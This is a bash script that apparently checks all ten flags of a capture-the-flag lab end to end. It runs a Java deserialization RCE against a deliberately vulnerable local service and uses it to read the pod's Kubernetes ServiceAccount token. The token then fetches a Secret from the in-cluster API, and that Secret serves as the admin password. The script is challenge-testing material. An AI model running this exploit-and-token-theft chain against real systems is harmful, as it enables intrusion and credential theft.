#!/usr/bin/env bash
# verify.sh — proves all 10 flags end-to-end against the freshly
# provisioned VM, the same way a player would: a genuine Java
# deserialization RCE against the published fleet-sync service (the
# serialized gadget is built by compiling Serialize.java together with
# the box's own real SyncTask.java -- a byte-for-byte-correct payload,
# not a guessed wire format), then the stolen pod ServiceAccount token
# used against the real in-VM Kubernetes API to read the Secret that
# doubles as the admin console's own password. Never a build-only
# shortcut.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2227
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
WEB_PORT=5080

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'cloudbreak-expert-k8sedge:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Compiling Serialize.java against the box's own real SyncTask.java =="
SSH "mkdir -p /tmp/serialize"
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  scripts/Serialize.java "$HOST:/tmp/serialize/Serialize.java"
SSH "cp /opt/k8sedge/docker/app/src/SyncTask.java /tmp/serialize/SyncTask.java"
SSH "cd /tmp/serialize && javac Serialize.java SyncTask.java"

# Sends a shell command through a genuine serialized SyncTask gadget
# and returns just its own output (the response's first line, "import
# accepted: SyncTask{...}", is this box's own confirmation text, not
# part of the command's output). The command text is written to a
# file over the OUTER ssh session's own stdin first -- the same safe
# pattern this project always uses for inline-code escapes -- since it
# nests local -> provisioning SSH -> Serialize's own stdin -> a `sh -c`
# invocation inside the target JVM.
rce() {
    local cmd="$1"
    SSH "cat > /tmp/serialize/cmd.txt" <<< "$cmd"
    SSH "java -cp /tmp/serialize Serialize < /tmp/serialize/cmd.txt > /tmp/serialize/payload.b64"
    SSH "curl -s -X POST --data-binary @/tmp/serialize/payload.b64 http://localhost:30500/sync/import" | tail -n +2
}

echo "== Flag 1-2: fleet-sync's own locally-served pages =="
F1=$(curl -s "http://localhost:$WEB_PORT/" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"
F2=$(curl -s "http://localhost:$WEB_PORT/docs" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: the verbose deserialization error itself (bad/foreign payload) =="
BAD_RESP=$(curl -s -X POST --data "bm90LWEtcmVhbC1qYXZhLW9iamVjdA==" "http://localhost:$WEB_PORT/sync/import")
F3=$(echo "$BAD_RESP" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"
echo "$BAD_RESP" | grep -qi "postImportCommand runs via Runtime.exec" || { echo "verbose error didn't leak the expected hint" >&2; exit 1; }

echo "== Flags 4/5/9/10: THE real Java deserialization RCE -- a genuine serialized =="
echo "== SyncTask gadget, reading every local proof file this box ships =="
RCE_OUT=$(rce "cat /opt/app/data/rce-proof.txt /opt/app/data/ops-notes.txt /opt/app/data/decommission-notes.txt /opt/app/data/compromise-complete.txt")
FLAGS_IN_ORDER=($(echo "$RCE_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}'))
[ "${#FLAGS_IN_ORDER[@]}" -eq 4 ] || { echo "expected 4 flags from the combined RCE read, got ${#FLAGS_IN_ORDER[@]}: $RCE_OUT" >&2; exit 1; }
check 4 "${FLAGS_IN_ORDER[0]}"
check 5 "${FLAGS_IN_ORDER[1]}"
check 9 "${FLAGS_IN_ORDER[2]}"
check 10 "${FLAGS_IN_ORDER[3]}"

echo "== Confirming the stolen ServiceAccount token is genuinely narrow -- listing =="
echo "== all namespace secrets (never granted) must be denied =="
LIST_DENIED=$(rce 'TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace); curl -sk -H "Authorization: Bearer $TOKEN" "https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets"')
echo "$LIST_DENIED" | grep -q '"code": *403\|Forbidden' || { echo "listing all secrets wasn't denied -- the RBAC grant isn't actually narrow: $LIST_DENIED" >&2; exit 1; }

echo "== Flag 6: real k8s API access -- the stolen ServiceAccount token reads the =="
echo "== one Secret this box's narrow RBAC grant actually allows =="
SECRET_RESP=$(rce 'TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace); curl -sk -H "Authorization: Bearer $TOKEN" "https://kubernetes.default.svc/api/v1/namespaces/$NS/secrets/nimbus-k8s-secrets"')
SECRET_B64_VALUE=$(echo "$SECRET_RESP" | python3 -c "
import sys, json
print(json.load(sys.stdin)['data']['value'])
")
F6=$(printf '%s' "$SECRET_B64_VALUE" | base64 -d)
check 6 "$F6"

echo "== Flags 7-8: the admin console, gated on Basic auth with that exact Secret =="
echo "== value as the password =="
F7=$(curl -s -u "admin:$F6" "http://localhost:$WEB_PORT/admin" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"
F8=$(curl -s -u "admin:$F6" "http://localhost:$WEB_PORT/admin/ops" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Confirming the admin console is actually gated (wrong password denied) =="
DENIED=$(curl -s -o /dev/null -w '%{http_code}' -u "admin:definitely-wrong" "http://localhost:$WEB_PORT/admin")
[ "$DENIED" = "401" ] || { echo "admin console wasn't gated (got $DENIED)" >&2; exit 1; }

echo
echo "All 10 flags verified end-to-end."
